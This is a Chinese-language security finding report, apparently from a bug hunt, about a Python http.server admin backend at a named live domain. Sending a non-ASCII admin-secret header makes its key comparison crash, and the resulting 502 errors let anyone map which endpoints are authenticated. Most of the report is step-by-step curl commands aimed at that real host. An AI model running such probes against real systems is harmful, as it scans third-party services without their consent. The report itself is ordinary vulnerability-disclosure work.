# 自研 Python http.server 后台：非 ASCII 密钥头触发 compare_digest 未捕获异常（502）→ 匿名区分鉴权路径 + 泄露常量时间比较实现

## 结论
目标 cdk.laogou.org 为自研 Python http.server 后台（卡密兑换/CDK 后台）。其鉴权接口 `/api/admin/cards`、`/api/admin/claims` 对 `x-admin-secret` 头做密钥比较时，使用 `hmac.compare_digest(str, str)` 类常量时间比较；当传入**非 ASCII** 字符（如 `äöü`、`测试密钥`）时，Python 3 抛出 `TypeError` 且未被捕获，导致后端连接中断，Cloudflare 前端返回 502 "error code: 502"。

同一非 ASCII 头打在非鉴权路由 `/api/health`、`/admin` 上均返回 200，ascii 值仍稳定返回 401，证明：
- 异常点被精确限定在「密钥校验代码路径」；
- 仅匿名请求即可触发；
- 后端语言为 Python、比较实现为常量时间比较（`compare_digest`），据此判定该密钥门无黑盒时序绕过空间；
- 异常兜底缺失（无自定义 500 处理）。

不构成数据读取或权限提升，严重度 low，归类 improper-error-handling（落库用 info-leak）。

## 复现步骤（照着可复现）
前置：无需任何凭据；目标经 Cloudflare 前门可达；建议 `-sk`，≥2s/请求控速。

1. 基线（确认路由挂鉴权）：
```bash
curl -sk -i "https://cdk.laogou.org/api/admin/cards?limit=1"
# 期望：HTTP 401 + {"ok":false,"detail":"unauthorized"}
```

2. 触发（非 ASCII 密钥值 → 502）：
```bash
curl -sk -i "https://cdk.laogou.org/api/admin/cards?limit=1" -H "x-admin-secret: äöü"
curl -sk -i "https://cdk.laogou.org/api/admin/claims?limit=1" -H "x-admin-secret: äöü"
# 期望：HTTP 502 + body 仅 "error code: 502"
```

3. 对照 A（排除 Cloudflare header 限制）：
```bash
curl -sk -i "https://cdk.laogou.org/api/health" -H "x-admin-secret: äöü"
curl -sk -i "https://cdk.laogou.org/admin" -H "x-admin-secret: äöü"
# 期望：均 HTTP 200（health 返回 {"ok":true,"storage":"mysql",...}）
```

4. 对照 B（排除服务崩溃）：
```bash
curl -sk -i "https://cdk.laogou.org/api/admin/cards?limit=1" -H "x-admin-secret: x"
# 期望：HTTP 401，后续请求仍正常
```

5. 指纹佐证：
```bash
curl -sk -i -X OPTIONS "https://cdk.laogou.org/api/admin/cards"
# 期望：HTTP 501 + "Unsupported method ('OPTIONS')"（BaseHTTPRequestHandler 默认页）
```

## 判据
- 非 ASCII 头只在鉴权路由 502、非鉴权路由 200、ascii 值 401 ⇒ 异常点 = 密钥校验路径（`compare_digest` 遇非 ASCII 抛 TypeError）。
- 据此可匿名标定哪些端点「校验过 x-admin-secret」，即鉴权面 oracle；并泄露后端语言（Python）与常量时间比较实现。

## 失败常见原因
1. 后端已加 try/except 兜底或统一 500 页 → 不再 502，oracle 失效；
2. Cloudflare 对非 ASCII header 整站 502 → 用步骤 3 的 /api/health 对照排除；
3. 源站改为 UTF-8 安全比较（先 encode 再比较）→ 非 ASCII 返回 401 而非 502。

## 证伪条件
若非 ASCII 头在任意路由均 502（Cloudflare 层限制）或 ascii 请求随之失败（服务崩溃），则本结论不成立。实测仅两条鉴权路由 502 且服务全程在线，故结论成立。